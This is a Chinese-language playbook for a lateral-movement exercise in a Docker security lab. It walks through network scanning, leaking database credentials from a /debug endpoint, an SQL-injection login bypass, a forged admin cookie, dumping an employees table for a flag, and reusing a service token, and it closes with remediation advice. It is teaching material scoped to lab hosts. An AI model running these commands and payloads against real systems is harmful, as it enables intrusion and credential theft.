# Playbook 03：內網橫向移動

情境：你已從 vuln-web 取得立足點（例如命令注入的反彈 shell），現在位於 `lab-internal` 網段。

授權範圍：本 lab 的 internal-app / internal-db。

## 1. 網段探索（在 attacker 容器）

```bash
docker compose exec attacker bash
nmap -sn 172.30.0.0/24
nmap -sV -p- internal-app internal-db
```

## 2. 找到內部入口

`internal-app:9000`

```bash
curl -s http://internal-app:9000/
curl -s http://internal-app:9000/debug      # 洩漏 DB 帳密
```

## 3. SQLi 登入繞過

```bash
curl -s -X POST http://internal-app:9000/login \
  -d "username=admin'-- &password=x"
# 回應 cookies: session_role=admin
curl -s http://internal-app:9000/admin -H 'Cookie: session_role=admin'
```

## 4. 直接打資料庫

`/debug` 拿到 `DB_USER/DB_PASS`，從 attacker 連 MariaDB：

```bash
mysql --skip-ssl -h internal-db -u app -p internal   # 密碼見 /debug 或 .env
# 或
nmap -sV -p 3306 internal-db
```

在資料庫裡找 `employees.secret`：

```sql
SELECT * FROM employees;
-- admin 的 secret: FLAG{internal_db_pwned}
-- svc_backup: backup token
```

## 5. 憑證再利用

把 `svc_backup` 的 token 拿去打其他服務（模擬橫向移動）。

## 修補

- 參數化查詢；移除 `/debug`；DB 用最小權限帳號。
- 網段分段與 egress 控制；服務間 mTLS。
- 定期輪替 service token。
